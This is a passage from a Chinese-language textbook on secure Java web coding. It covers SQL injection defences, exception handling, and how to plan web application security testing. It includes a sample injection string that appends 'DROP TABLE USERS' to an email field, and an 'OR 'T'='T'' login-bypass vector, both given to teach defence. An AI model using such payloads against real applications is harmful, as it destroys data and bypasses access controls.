上述语句生成的查询意味着，如果用户名是 anything，或者 1=1（这是一个真条件），那么查询就成功，用户被验证进入应用程序。之所以如此，是因为 1=1 始终是一个真条件，并且由于语句包含 OR，该语句实现了其目标，允许攻击者向应用程序进行身份验证。现在让我们探讨一个更危险的示例。例如，应用程序通常包含一个字段，用户在其中输入他/她已在应用程序中注册的电子邮件地址，以便应用程序验证并发送用户忘记的密码。易受攻击的应用程序用于访问数据库的查询如下：

```
"SELECT username, password, full_name, email from USERS where email = '" + userEmail
```

试图造成最大损害的攻击者可以编写以下查询：

```
anon@anon.com); DROP TABLE USERS; --
```

这将构建以下 SQL 语句：

```
SELECT username, password, full_name, email FROM USERS where email = 'anon@anon.com'; DROP TABLE USERS; --';
```

如果数据库不是只读的且数据库输入未经过清理，那么整个表 USERS 将被删除，应用程序将丢失其 USERS 表。

从上述示例中可以清楚地看出，从动态生成的用户输入生成 SQL 查询非常危险，是导致 SQL 注入攻击的主要原因之一。应用程序的所有数据库调用都应基于参数化语句。从多个角度来看，参数化 SQL 查询非常有益。安全性和性能是两个主要好处。从安全性角度来看，参数化 SQL 查询通过将 SQL 逻辑与所提供的数据分开来帮助提高安全性。参数化 SQL 查询会导致转义危险字符，例如单引号、双引号和反斜杠字符。如果查询是动态构建的，则必须单独编写转义函数。这不推荐，因为转义函数非常重要，编写不当的这些函数可能导致 SQL 注入攻击。

性能是参数化 SQL 查询的另一个好处。参数化 SQL 查询只需要每个查询解析一次。一旦查询运行多次，参数化查询执行的预解析活动将确保在执行时减少数据库引擎的负载，因此与基于用户输入动态构建查询相比，查询得到了优化。

##### 10.3.1.2 使用 PreparedStatement 参数化 SQL 查询

语句是用于执行静态 SQL 语句并返回其产生的结果的对象，而 PreparedStatement 对象类似于常规 Statement 对象，可用于执行 SQL 语句。应注意的重要区别是，PreparedStatement 中的 SQL 由数据库预编译以实现更快的执行。一旦 PreparedStatement 被编译，仍可以通过调整预定义参数对其进行自定义。预编译语句在需要反复运行相同常规 SQL 命令的应用程序中很有用。

##### 10.3.1.3 缺乏输入验证

输入验证也是确保针对 Web 应用程序及其数据库的 SQL 注入攻击不成功的重要要求。攻击者依赖于未正确验证（或未验证）的输入来执行 SQL 注入和其他类型的攻击，例如 XSS。输入验证可以根据本章前一节讨论的实现进行。需要注意的是，服务器端的输入验证并不消除参数化 SQL 查询的必要性，反之亦然。基于纵深防御原则（在第 2 章中介绍过），重要的是要理解必须有多重防御，以确保攻击者无法通过绕过单一防御机制来实施攻击。

##### 10.3.1.4 有缺陷的错误处理

攻击者在执行 SQL 注入攻击时高度依赖应用程序错误消息。例如，攻击者首先提交带有精心构建的 SQL 查询的 HTML 表单，以检查数据库输入的清理情况。有时，攻击者只需在表单中包含一个单引号以及常规输入数据，HTTP 500 错误就会显示给攻击者，表明输入实际上正在被解析。除了错误之外，几个应用程序还会显示异常的堆栈跟踪，并为攻击者提供关于失败 SQL 语句的宝贵信息，并提供关于数据库架构的线索。利用现有信息，攻击者可能能够利用 SQL 注入来攻击应用程序。重要的是要确保不会向应用程序的用户报告泄露敏感信息的错误。OWASP Top Ten 2007 还将不当的错误处理列为关键漏洞之一，用于



Web 应用程序。防止通过错误处理缺陷导致信息泄露的基本要求之一是创建一个自定义错误页面，该页面不向用户泄露任何敏感信息。这样，攻击者就无法获取可用于危害应用程序的进一步信息。

### 10.4 Java 中的错误和异常

异常是中断程序正常流程的事件。任何事件都可能是异常，但在 Java 中，我们通常在发生错误时使用异常。因此，我们通常将异常称为 Java 的 *错误处理系统*。以下段落描述了开发人员应培养的一些最佳实践，以确保错误和异常得到正确处理，并且堆栈跟踪不会抛给应用程序的用户。

#### 10.4.1 相关性

方法只能抛出与其接口相关的异常。例如，构造函数 `java.io.FileInputStream.FileInputStream(String name)` 抛出 `FileNotFoundException`。在这种情况下，应用程序尝试打开磁盘上的文件以读取字节。此构造函数抛出 `FileNotFoundException` 是合理的。但如果它抛出一个不相关的异常，那就完全没有意义了。这个异常在 `FileInputStream` 上下文中将没有意义。

#### 10.4.2 异常封装

假设一个方法正在抛出从另一个方法接收到的异常。这种情况在任何应用程序编程环境中都不是非常常见的场景。开发人员确保应将其封装在本地生成的异常类中。

请看一小段代码：

```
try {
    return new FileOutputStream(fileName);
} catch (EndOfFileException e) {
    throw new ActionException(e);
}
```

上面的 try-catch 块显示了由 `FileOutputStream` 构造函数生成的异常，并将其封装在另一个异常（即 `ActionException`）中抛给堆栈跟踪中的下一个方法，以便只抛出与接口相关的异常。捕获此异常的方法可以随时使用 `getCause()` 方法获取封装在主异常中的 `EndOfFileException` 的相关信息。

#### 10.4.3 原因

应用程序开发人员必须确保异常正确反映其原因。一种处理方法是生成单独且特定的异常。但这种方法代码量很大，可能会导致大量异常类，而管理这些类可能会成为问题。另一种方法是创建一个通用异常并描述其原因。这种方法更简洁，但使得处理不同情况变得困难。最佳方法是采取折中方案。

#### 10.4.4 命名异常

异常的名称应始终有意义，并必须表达其原因。例如，`java.io.IOException` 名称很好，告诉你 IO 操作出现了问题。类 `java.lang.Exception` 为标准 Java API 未管理的所有情况提供了一个通用异常类。因此，避免使用 `java.lang.Exception` 是一种良好的做法，因为它过于通用，提供的关于出了什么问题的信息太少。相反，开发人员可以创建特定的异常，例如 `AccountNumberNotFoundException`。

#### 10.4.5 平衡捕获

在任何 try-catch 代码块中，可能存在多个捕获场景，这些场景可以用 try 块中发生的任何错误的一个 catch 块来管理。这不是一种良好的做法，在这种情况下的最佳做法是包含如下所示的尽可能多的 catch 块：

```
try {
...
} catch (ClassCastException e1) {
...
} catch (FileNotFoundException e) {
...
} catch (IOException e) {
...
} catch (Exception ex) {
...
```

#### 10.4.6 使用 Finally

必须注意的是，Java 编程代码中的 finally 块是无论 try 块是否成功或是否抛出异常都会执行的代码。应用程序开发人员经常忽略这部分，这会导致执行系统中出现大量资源相关问题。在处理系统资源（如文件或数据库连接）时，这一点非常重要。如果抛出了异常（通常你无法真正确定何时会发生），那么可能会发生你无法执行一些清理代码，从而导致资源未释放或对象处于不一致状态。代码中的 finally 块有助于确保这些资源被正确关闭，并且执行环境保持健康状态。

#### 10.4.7 尽早抛出，迟捕获

这基本上意味着开发人员应在异常发生时立即抛出，并延迟捕获，等待收集并准备好所有处理所需的信息后再捕获。这可能是关于异常处理最重要的原则。

### 10.5 总结

我们深入探讨了一些需要遵循的安全编码实践，以全面开发安全的 Web 应用程序。安全编码实践需要补充强大的访问控制机制、加密系统和日志记录，才能成为真正安全的 Web 应用程序。大多数 Web 应用程序攻击（如 XSS 和 SQL 注入）都是由不安全的编码实践造成的。我们探讨了验证用户输入和编码 Web 应用程序输出的必要性。这些实践防止注入攻击，攻击者试图通过脚本注入或 SQL 注入攻击来危害应用程序。我们还探讨了一些 Java 包、类和接口，例如 Regex、StringEscapeUtils 和 URLEncoder，它们为防范上述注入攻击提供了有效的安全措施。我们还深入探讨了安全数据库操作，以及借助 Java 中的 PreparedStatement 类对数据库查询进行参数化的必要性。最后，我们探讨了一些错误和异常处理的概念，并强调了与安全相关的一些最佳实践。

## 测试 Java Web 应用程序的安全性

## Web 应用程序安全测试

设计和开发安全的 Web 应用程序很重要。在部署到生产环境之前对其进行测试同样重要。对 Web 应用程序进行安全测试是一项关键要求，因为它可以让开发人员大量了解 Web 应用程序的安全功能。在软件开发生命周期过程中，可能会有多个错误和漏洞潜入 Web 应用程序，只有在测试后才会发现这些错误并随后予以纠正。本章探讨了 Web 应用程序安全测试的各种实践，并详细介绍了个人和组织在开发 Web 应用程序安全的强大测试程序时可以采取的方法。

### 11.1 Web 应用程序安全测试概述

#### 11.1.1 Web 应用程序安全测试——入门

我们已经探讨了当前场景中 Web 应用程序的重要性。开发 Web 应用程序时，将安全作为重要考虑因素很重要。我们已经在本书第 2 节中详细探讨了可用于保护 Web 应用程序的各种技术和实践。但是，在将任何 Web 应用程序部署到生产环境或客户环境之前，对其进行测试是明智的。传统上，应用程序仅针对功能和性能进行测试，但随着 Web 应用程序数量的增加，全面对 Web 应用程序进行安全测试已成为一项重要实践。

可以通过结合白盒测试和黑盒测试技术来实现 Web 应用程序的全面安全测试。





##### 11.1.1.1 黑盒测试

黑盒技术是指将 Web 应用程序视为黑盒的技术；换句话说，这些测试技术不会深入应用程序的代码，而是使用某些外部技术来测试应用程序的安全性，这些外部技术用于利用 Web 应用程序中存在的漏洞。黑盒测试模拟真实场景，攻击者会利用 Web 应用程序的表单字段、URL、参数篡改等方式识别和利用某些 Web 应用程序漏洞。常用于对 Web 应用程序进行黑盒安全测试的两种做法是漏洞评估和渗透测试。

###### 11.1.1.1.1 漏洞评估

漏洞评估（VA）可定义为对组织 IT 基础设施组件和资产的弱点进行系统性评估，以及如何通过适当的安全控制和建议来缓解这些弱点，以修复对风险、威胁和漏洞的暴露。VA 是一个过程，由个人或一组人员运行多项测试，以评估 Web 应用程序中存在的漏洞的数量和类型。VA 是一项重要的练习，当有效执行时，会提供关于漏洞类型、漏洞严重程度以及漏洞可能补救措施的关键信息。VA 可以通过手动和自动化工具的组合来执行。市场上有几种可用于对 Web 应用程序执行 VA 的应用程序，可提供所发现漏洞、漏洞严重程度、漏洞性质以及修复所述漏洞的可能建议的详细信息。大多数自动化 VA 工具还提供评分，这些评分基于行业标准的漏洞评分系统计算得出，并根据这些评分指标得出漏洞的严重程度。

在进行全面的 VA 时，手动技术也很重要。尽管自动化 VA 工具可以执行一定程度的漏洞评估，但它们无法捕获 Web 应用程序中可能存在的所有漏洞。手动 VA 技术用于更深入地探索已识别的漏洞，并对 Web 应用程序中存在的缺陷授权控制和业务逻辑缺陷等某些漏洞进行严格评估。我们将在第 12 章详细探讨一些自动化和手动 VA 技术。

###### 11.1.1.1.2 渗透测试

渗透测试可定义为使用经过批准的合格人员对系统进行真实世界攻击的过程，以便在他人发现并利用之前识别并纠正安全弱点。渗透测试（PT）是比漏洞评估更进一步的过程。这些测试旨在以攻击者会恶意利用 Web 应用程序漏洞的方式利用已识别的漏洞。在渗透测试中，测试人员会收集信息、枚举漏洞，最后利用给定的漏洞并获得对系统的访问权限。渗透测试的依据是模拟对 Web 应用程序的真实世界攻击，并展示由坚定的攻击者针对 Web 应用程序实施的攻击的概念验证。PT 也可以使用自动化工具来执行，但通常手动执行时更有效，或者至少同样有效，因为渗透测试涉及多个过程，包括权限提升或获得对系统的访问权限，这些过程可能无法由自动化工具充分模拟。我们将在第 12 章介绍 PT 技术。

##### 11.1.1.2 白盒测试

Web 应用程序的白盒安全测试是将 Web 应用程序视为白盒；换句话说，这种安全测试涉及深入应用程序代码以识别潜在的安全漏洞并将其提请注意。白盒技术对 Web 应用程序非常有用，因为黑盒测试虽然有益，但无法希望覆盖应用程序的整个范围来找到不安全代码的实例。Web 应用程序的白盒安全测试涉及精确定位不安全代码的使用，直至发生使用的行号。白盒测试由了解安全编码实践的代码审查人员执行。我们将在第 12 章详细讨论白盒安全测试和代码审查。

#### 11.1.2 Web 应用程序安全测试的必要性

我们已经指出，在实施和部署应用程序之前进行测试始终是明智的。应执行测试以确保应用程序按架构师和设计师设想的方式运行。以前，应用程序主要只针对性能和功能进行测试。然而，在当前场景中，安全是一个极其重要的考虑因素，必须成为应用程序开发生命周期的一部分。我们已经强调了构成 Web 应用程序安全测试的一些概念和实践，例如 VA 和 PT。现在让我们探讨 Web 应用程序安全测试的一些必要性。它们如下：

- 成本节约
- 声誉

##### 11.1.2.1 成本节约

成本可能是任何应用程序开发工作中最重要的考虑因素。对于拥有不断增长的互联网存在的任何组织来说，Web 应用程序是一笔相当大的开支。Web 应用程序的成本包括开发工作、部署工作和维护工作，这是一项沉重的成本考虑因素。对 Web 应用程序进行全面的安全测试可以带来巨大的成本节约，因为它确保 Web 应用程序不必因应用程序代码中的安全缺陷而频繁进入开发周期。开发人员根据设计要求创建 Web 应用程序，但存在多种情况，人为错误会不经意地进入开发过程，从而导致 Web 应用程序中出现安全漏洞。

一旦应用程序部署到生产环境中并且这些安全漏洞被发现，代码质量就会受到质疑，应用程序将被迫返回开发阶段，在此阶段对代码进行修正后重新部署。在某些不幸的情况下，此循环可能会发生多次，给开发代码的组织以及部署和使用该代码的组织造成巨大的财务损失。未经安全测试部署的应用程序往往要经历多个开发周期，这对组织的财务状况造成重大影响。

##### 11.1.2.2 声誉

为客户开发应用程序或为自身需求开发应用程序的组织都需要非常警惕不测试 Web 应用程序安全性所带来的声誉后果。每个组织都有其声誉，这些声誉是经过长时间建立起来的。客户期望此类组织不仅提供高质量的服务，还要提供一个安全的环境来进行涉及敏感信息的交易。

在部署到此类关键任务环境之前，Web 应用程序需要进行全面审查，因为任何安全入侵甚至被发现的安全漏洞都可能对组织的声誉和信誉产生长期影响。此外，组织还可以通过全面的安全测试、安全的应用程序开发生命周期等方式展示其对安全的承诺。

#### 11.1.3 Web 应用程序安全测试的一些基本事实

对 Web 应用程序进行安全测试是一项备受推荐的最佳实践；然而，在测试 Web 应用程序时，有一些重要的点需要牢记。它们如下：

- 依赖自动化漏洞评估工具
- 职责分离
- 测试人员的知识
- 安全测试的纵深防御

##### 11.1.3.1 依赖自动化漏洞评估工具

Web 应用程序漏洞是测试 Web 应用程序安全漏洞的一个重要方面。我们已经指出，对 Web 应用程序进行漏洞评估有两种方法——手动和自动化漏洞评估工具。当今市场上充斥着多种 Web 应用程序漏洞评估工具。这些工具当今广泛普及，因为它们易于使用并且能快速生成专业报告。这些工具通常还配备多种功能，用于查找 Web 应用程序漏洞的最新动态，并适用于 Java、PHP、.Net 等多种 Web 应用程序开发平台。它们还配备功能，用于检测和识别存在于底层服务基础设施元素（如应用程序服务器、Web 服务器、数据库和操作环境）中的漏洞。

自动化工具不应被视为 Web 应用程序漏洞评估的万能药。自动化 Web 应用程序安全漏洞扫描工具不会执行全面的漏洞评估。它们对于进行初步漏洞评估以识别 Web 服务器、应用程序服务器和数据库中存在的漏洞，甚至发现跨站点脚本和基本 SQL 注入等漏洞很有用。然而，它们通常并不擅长处理逻辑缺陷。

逻辑缺陷是指由于业务逻辑实现不当或不完善而成为 Web 应用程序一部分的缺陷。例如，如果用户可以操纵电子商务应用程序中的数量输入字段以包含负数，那么可能会出现一种情况，导致“购买”的资金被记入攻击者账户。攻击者通常会花时间和精力研究特定应用程序（即业务流程）的工作流，并尝试通过跳过流程步骤或操纵流程中的输入来操纵该流程，这可能导致安全事件。例如，授权不当也是一种业务缺陷，其中应用程序的用户能够通过操纵应用程序的授权机制来访问其无权查看的信息。





此类缺陷无法通过 Web 应用程序漏洞评估工具识别。这些工具也无法检测跨站点请求伪造等高级攻击。例如，大多数 Web 应用程序漏洞扫描工具无法向 Web 应用程序发送幻影请求，迫使应用程序执行未由应用程序当前登录用户执行的操作。此外，大多数 Web 应用程序扫描工具无法持续执行更高级的 SQL 注入攻击，这些攻击基于攻击者针对 Web 应用程序尝试 SQL 注入攻击时引发的错误。在 Web 应用程序安全测试中，非常需要人类的认知和创造能力。

Web 应用程序漏洞评估工具必须成为 Web 应用程序漏洞评估的一部分，因为它们有助于初步了解并暴露多个漏洞。如果是人工操作，识别此类漏洞通常需要花费更长的时间。然而，重要的是由经验丰富且知识渊博的团队进行手动评估，深入测试 Web 应用程序的安全性。

##### 11.1.3.2 职责分离

分离开发环境和测试环境非常重要，以确保 Web 应用程序安全评估结果的完整性保持不变。职责分离是一个简单的概念，但在 Web 应用程序安全测试中，原则上很少得到遵循。应该有独立的团队来执行 Web 应用程序安全测试。该团队不应由应用程序的开发人员组成。此外，审查 Web 应用程序代码的人员（在白盒测试的情况下）也应是代码作者以外的人员，并且应是具有丰富 Web 应用程序安全测试和/或开发经验的人员，能够在 Web 应用程序开发过程中轻松快速地识别不安全的编码实践。同样重要的是，测试和开发环境的系统应分开，并且开发环境和测试环境之间也应有逻辑分段。开发人员不应能够访问测试环境并影响测试过程。

##### 11.1.3.3 测试人员的知识

如果没有知识渊博的测试团队参与执行和完成安全测试程序，Web 应用程序安全测试将变得毫无用处。虽然执行测试并完成测试很重要，但更重要的是分析漏洞评估或代码审查的结果，并根据已识别漏洞的风险客观量化结果。在多种情况下，已进行的 Web 应用程序漏洞评估或渗透测试仍然无效，因为执行测试的人员无法理解上述测试练习的结果，并可能不恰当地分类或排名已识别的漏洞。例如，缺乏输入验证是 Web 应用程序的关键漏洞，但如果将其分类为低危漏洞或排名不当，将使整个漏洞评估/渗透测试无效，并导致漏洞在 Web 应用程序中继续存在，一旦应用程序发布到生产环境就会产生影响。

测试人员的知识起着极其重要的作用，尤其是在白盒测试中，测试人员会彻底检查源代码以查找不安全编码实践的痕迹。在这种情况下，测试人员必须了解什么是不安全的编码实践，并且，还必须能够追踪此类实例，并向开发人员提供更安全替代方案的建议。

对于认真对待 Web 应用程序安全的组织来说，开发人员和测试人员的培训证明是非常宝贵的。执行白盒测试和黑盒测试的测试人员必须了解 Web 应用程序平台或平台以及应用程序中可能存在的各种安全漏洞的最新信息。他们还应能够提供建设性的建议来纠正发现的异常。

##### 11.1.3.4 安全测试的纵深防御

我们已经了解到，纵深防御是强大信息安全实践的关键要求之一。单一机制或措施不足以保护敏感信息，只有分层安全实践才能确保对关键信息资产的风险得到有效缓解，或者至少降低。纵深防御同样适用于安全测试。安全测试必须采用纵深防御的概念进行。不应有一种安全测试占据主导地位而另一种完全缺失。例如，仅执行黑盒测试会导致安全测试过程不全面。同样重要的是通过有效的源代码审查进行白盒测试，并在安全测试措施之间取得平衡。这确保了由于开发过程中的缺陷可能产生的任何风险都能根据严重性和风险得到有效识别和缓解。

#### 11.1.4 将安全测试集成到 Web 应用程序风险管理中

众所周知，软件开发生命周期（SDLC）是 Web 应用程序开发工作中最重要的控制因素。SDLC 是任何组织从应用程序构思到维护所遵循的过程。生命周期由构成 SDLC 的关键阶段组成。首先开发应用程序的需求；随后根据这些需求设计应用程序。接下来，根据创建的设计规范开发应用程序。在应用程序开发期间及开发后，应用程序会针对性能、功能和安全性进行广泛测试。一旦应用程序完成开发和测试阶段，应用程序将部署到生产环境，并需要持续维护和监控。SDLC 已在图 11.1 中说明。

我们现在应该回顾第 5 章中关于 Web 应用程序风险管理的学习内容，因为这对于理解 Web 应用程序安全测试的方法至关重要。Web 应用程序风险管理包括三个阶段，即风险评估、风险缓解和持续评估。风险评估是风险管理过程的第一阶段，在此阶段了解 Web 应用程序存储/处理/传输的关键信息资产面临的风险。关键信息资产会被建档，会创建威胁模型，并根据严重性识别和排名风险。风险缓解是风险评估阶段中识别和评估的风险通过应用程序的设计、开发和测试过程得到缓解的阶段。风险缓解阶段是风险管理过程中的关键阶段，因为它需要确保通过安全设计、安全开发过程，最后通过全面的安全测试过程来缓解或至少降低对关键信息资产的风险。风险管理过程与 SDLC 密切相关，以创建安全的 SDLC。安全的 SDLC 是指在 SDLC 过程的每个步骤中都考虑安全，从而使应用程序对外部安全，并在整个生命周期中保持高水平的安全性。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_267_0.png)

图 11.1 软件开发生命周期阶段。

作为 SDLC 的组成部分，Web 应用程序安全测试需要集成到风险管理过程中。应在 SDLC 的各个节点对 Web 应用程序进行安全测试，以确保应用程序的安全功能按设计运行。白盒和黑盒测试技术以及定期审计和评估将确保应用程序具有强大的安全实现。图 11.2 说明了 SDLC 与风险管理过程之间的关系。

### 11.2 设计有效的 Web 应用程序安全测试实践

#### 11.2.1 Web 应用程序安全测试方法

与信息安全中的其他所有事情一样，对 Web 应用程序进行安全测试需要一种有条不紊的方法，以确保其全面且有效。测试应基于记录在案的测试程序进行，该程序结合了多种测试技术，从而为 Web 应用程序产生有效且全面的测试活动。这些活动应在 SDLC 的不同阶段执行，以确保对 Web 应用程序的完整覆盖。这些活动如下：



![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_268_0.png)

图 11.2 SDLC 与风险管理流程的关系。

- 风险评估—在需求和设计阶段
- 代码概览—在开发阶段
- 代码审查—在开发阶段
- 漏洞评估和渗透测试—在测试阶段
- 配置管理测试—在测试和部署阶段
- 变更管理和验证—在维护阶段
- 定期健康检查—在维护阶段

##### 11.2.1.1 风险评估—在需求和设计阶段

风险评估是在安全 Web 应用程序的 SDLC 需求和设计阶段执行的一项重要活动。虽然风险评估从技术上讲不是安全测试操作，但它被视为一种识别和验证措施。风险评估过程包括从以下方面考虑 Web 应用程序——了解应用程序架构、其用户和关键信息资产；识别安全策略和目标；以及了解和分析可能影响 Web 应用程序的威胁。

Web 应用程序的详细安全要求基于风险评估练习中对威胁进行分析和建模的结果制定。这些要求在设计阶段进行验证，此时架构师和应用程序设计人员使用这些安全要求来设计应用程序。就安全测试而言，风险评估练习中最重要的方面是威胁建模活动。威胁建模活动是针对威胁利用特定漏洞的多种场景的汇合。此基本威胁配置文件的威胁模型可以包含各种场景。攻击者可以执行跨站点脚本攻击并获取用户会话访问权限，进而获取用户帐户访问权限。攻击者还可以执行 SQL 注入，从而获取包含用户信息的数据库访问权限。

威胁建模活动提供的益处多种多样：其一，它有助于为 Web 应用程序创建安全要求；其二，可以创建安全测试活动来模拟预设的威胁场景，以验证应用程序能够抵御这些攻击。例如，可以基于创建的威胁模型制定一项安全测试措施，其中测试人员检查 Web 应用程序中的跨站点脚本漏洞，主张跨站点脚本可能被用作攻击 Web 应用程序的攻击向量之一。

##### 11.2.1.2 代码概览—在开发阶段

必须注意的是，代码概览不是代码审查。代码审查是对应用程序开发人员开发的代码进行更详细的理解和评估。代码概览更好地被称为对应用程序代码的巡视式查看，以了解代码的逻辑和流程。代码概览是组织的信息安全团队、软件质量团队或应用程序架构师可以执行的一个过程，以高层次了解应用程序代码的逻辑和流程。此练习可以在 SDLC 开发阶段的所有阶段执行，以确保开发人员没有偏离为其设定的轨道，特别是关于所涉 Web 应用程序的安全性。这些概览可以由组织中负责安全和质量的高级利益相关者作为常规程序执行，为正在开发的应用程序代码增加一层评估。

##### 11.2.1.3 代码审查—在开发阶段

代码审查是可针对 Web 应用程序执行的最佳白盒安全测试类型。代码审查是一个过程，由个人或一组人详细检查应用程序代码，以查找不当和不安全的编码实践。代码审查旨在识别不安全的编码实践——例如，使用 SQL 语句而非 SQL PreparedStatement——并将问题提请开发团队注意。由于代码概览由架构师或安全专家执行，因此在掌握应用程序逻辑和流程的基本知识后，对 Web 应用程序进行详细代码审查将更加容易，这项活动也因此得到加强。

代码审查可以在开发过程中的定期间隔执行。必须注意的是，代码审查只能由应用程序开发人员以外的个人执行。代码审查通常在开发某些应用程序模块或完成 Web 应用程序的某些关键功能后进行。

当今市场上存在多种自动化代码审查工具。这些工具可以识别不安全编码实践的实例及其所在行，并帮助代码审查人员对 Web 应用程序代码进行全面且有效的代码审查。

##### 11.2.1.4 漏洞评估和渗透测试—在测试阶段

漏洞评估和渗透测试是两项互补的活动，构成了 Web 应用程序黑盒安全测试的基石。漏洞可能存在于应用程序本身，例如，缺乏输入验证是有缺陷的编码实践，从而导致易受攻击的应用程序。漏洞也可能由于底层应用程序平台元素（如 Web 服务器、应用程序服务器或数据库和操作系统）而存在。漏洞评估旨在识别 Web 应用程序及其底层平台元素中存在的所有可能漏洞。然后应按严重程度对这些漏洞进行排序和分析。同样，渗透测试旨在提供概念验证，说明攻击者如何利用某些漏洞并获取应用程序中包含的敏感信息访问权限。渗透测试应由熟练人员执行，这些人员有测试 Web 应用程序安全性的经验。

必须注意的是，在此阶段对 Web 应用程序执行的漏洞评估和渗透测试大多作为最后一刻的检查，以确保应用程序在生产环境中不易受攻击。在执行 VA 和 PT 等黑盒测试之前，必须进行彻底的代码审查和其他白盒测试程序，以消除应用程序的大部分漏洞。

如果由外部方和组织内部利益相关者共同执行漏洞评估和渗透测试，将是非常有价值的。这项活动的好处在于，应用程序既从外部世界（互联网）也从内部网络（企业局域网）的角度评估漏洞；由于需要保护关键信息免受恶意内部人员和外部人员的威胁，从这两个角度执行漏洞评估和渗透测试能更大程度地保证 Web 应用程序的安全实现。聘请外部方执行 VA 和 PT 的另一项切实好处是，他们能对 Web 应用程序的安全功能提供客观且全面的视角。在多种情况下，内部审查可能专注于特定的安全领域，而忽略其他几种可能性。通过聘请第三方，可能会发现 Web 应用程序其他元素中的漏洞，从而提供更全面的 Web 应用程序安全实现视角。

##### 11.2.1.5 配置管理测试—在测试和部署阶段

虽然 Web 应用程序在开发时采用了理想的访问控制、加密、日志记录和安全编码实践，但如果应用程序以不安全的方式配置用于使用，则可能导致应用程序面临各种攻击。Web 应用程序的配置包括其底层平台基础设施（如 Web 服务器/应用程序服务器、数据库、文件系统、操作系统和网络）的配置。所有这些元素也必须进行配置，以确保 Web 应用程序安全。这些元素的非必要服务应被禁用，并应避免不必要的提供对应用程序或其系统访问权限的接口。默认用户名和密码、不安全的服务以及 root 权限等问题，是 Web 应用程序及其底层元素中发现的一些漏洞。配置管理测试旨在检查这些平台元素的不安全配置，并确保这些元素不易受攻击。

补丁管理也是 Web 应用程序平台元素（如 Web 服务器、应用程序服务器和数据库）的重要考虑因素。不时会发现，针对 Web 服务器、应用程序服务器、数据库和操作系统的漏洞利用程序正在被编写，原因是该程序版本中存在某个漏洞。平台供应商在了解漏洞利用程序后会发布补丁以防范这些漏洞利用，组织应用这些补丁以防范影响这些平台的漏洞利用至关重要。

配置管理还扩展到 Web 应用程序本身可能执行的配置。例如，某些 Web 应用程序允许在 Web 应用程序的管理界面中设置密码强度、复杂性、密码历史记录和锁定尝试次数等密码管理功能。同样重要的是，这些配置方面必须安全，配置管理测试人员有责任确保作为 Web 应用程序固有部分存在的安全配置设置根据需要启用/禁用，以实现最佳安全性。





配置管理测试需要在应用程序部署到生产环境或应用程序上线之前进行。这有助于确保在应用程序部署之前检测并纠正任何与配置相关的漏洞。

##### 11.2.1.6 变更管理与验证——维护期间

变更管理本质上是项目中采用的一整套流程，旨在确保变更以可见、受控且有序的方式实施。变更管理的目标是确保变更的整个过程——从发起到部署和监控——都能有条不紊地进行。在开发应用程序时，变更管理也是必要的，以确保应用程序中的任何变更都先经过讨论、批准，然后才实施。部署阶段的变更管理包括针对 Web 应用程序的补丁管理、配置更改、操作系统或其他平台资源的升级等等。变更必须首先作为“变更请求”提出，申请方必须说明变更的原因。变更请求由跨职能主管（如 IT 负责人、信息安全官和/或数据所有者）批准。然后，变更会在预发布环境中进行测试，以观察其对生产环境中数据的影响，只有在测试结果为正面后，变更才会推出。此外，还制定了变更请求回滚的程序，以防变更对系统产生不利影响。

##### 11.2.1.7 定期健康检查——维护期间

一旦应用程序在某个环境中部署，并不意味着该应用程序不再需要任何进一步的测试、检查和评估。事实上，当应用程序部署在实时生产环境中时，保持其平稳运行面临巨大挑战。健康检查是指结合配置管理测试以及定期漏洞评估和渗透测试活动的检查，旨在确保应用程序不会因时间推移（平台元素中的某些漏洞被利用）或在一段时间内处于非安全配置状态而易受各种威胁的影响。健康检查旨在识别并纠正这种情况下的任何异常。

#### 11.2.2 有效安全测试的威胁模型

我们已在第 11.2.1.1 节中探讨过，威胁模型对 Web 应用程序的安全测试非常有益。现在，我们将深入探讨如何最有效地使用威胁模型（在风险评估阶段创建）来构建有效、深入且全面的安全测试实践。

让我们回顾一下第 5 章中关于威胁模型的学习内容。相应地，威胁模型是特定威胁如何识别并利用给定漏洞或一组给定漏洞来攻破应用程序并获取敏感信息资产访问权限的详细场景。迄今为止，我们已了解威胁模型可用于了解各种威胁来源及其访问敏感信息资产的访问点。然后，这些信息用于推导 Web 应用程序的安全需求。然而，这并非威胁模型的唯一用途。在对 Web 应用程序进行安全测试时，威胁模型证明是非常宝贵的。安全测试人员可以使用威胁模型来设计安全测试，以识别 Web 应用程序中的潜在漏洞并利用这些漏洞攻击用户。威胁模型可用于为应用程序中存在的各种用例开发安全测试程序，以设计有效且全面的安全测试。例如，让我们探讨登录 Web 应用程序的典型用例，然后探讨其滥用案例。

##### 11.2.2.1 基本用例

基本用例场景如下：

- 用户访问 Web 应用程序，应用程序向其显示登录屏幕。其中包含用户名和密码字段。
- 用户在字段中输入用户名和密码。
- 系统根据输入的用户名和密码验证用户，并将用户登录到系统中。

##### 11.2.2.2 替代流程

此用例场景的替代方案如下：

- 如果用户输入无效用户名，则应用程序显示错误，并再次向用户显示登录页面。
- 如果用户输入正确的用户名但错误的密码，则应用程序显示错误，并再次向用户显示登录页面。
- 如果用户连续三次输入正确的用户名但错误的密码，则应用程序显示错误，指出用户帐户已锁定，用户应通过回答密码问题来重置其帐户密码。

##### 11.2.2.3 威胁模型

此处的基本威胁场景是，攻击者希望绕过应用程序的访问控制机制，以获取应用程序合法登录用户可用的资源。让我们基于此特定用例，探讨可用于实现此目的的各种详细威胁场景（威胁模型）。

- 攻击者可能尝试使用应用程序的登录字段执行 SQL 注入攻击，以获取用户数据库的访问权限，然后以用户身份登录。攻击者可能会使用类似 'value' OR 'T'='T' 的 SQL 注入向量来绕过访问控制系统。
- 攻击者可能使用强制浏览直接访问应用程序的受限页面（即无需向应用程序进行身份验证）。例如，攻击者可能尝试通过强制浏览直接访问页面 admin.jsp。
- 攻击者可能会篡改提交到 Web 服务器的身份验证参数，从而允许访问应用程序的资源。在多种情况下，应用程序会根据发送到服务器的参数（例如名为“authenticated”、值为“Yes”或“No”的参数）来验证登录是否成功。攻击者可能会将这些参数修改为“Yes”以登录 Web 应用程序。
- 攻击者可能能够篡改会话标识符以访问合法用户会话。攻击者可能能够猜测不安全的会话标识符（如 0001）并将其递增，以访问用户会话。

由此可见，威胁模型在开发针对 Web 应用程序的全面安全测试（在漏洞评估期间运行）方面非常有用，甚至可以作为代码审查活动的一部分，用于查找不安全的编码实践。

#### 11.2.3 Web 应用程序安全测试——关键成功因素

开发和维护有效的 Web 应用程序安全测试实践时，需要牢记许多因素。它们如下：

- 补丁-修复方法 vs. 安全 SDLC
- 测试频率
- 安全文档
- 测试组合

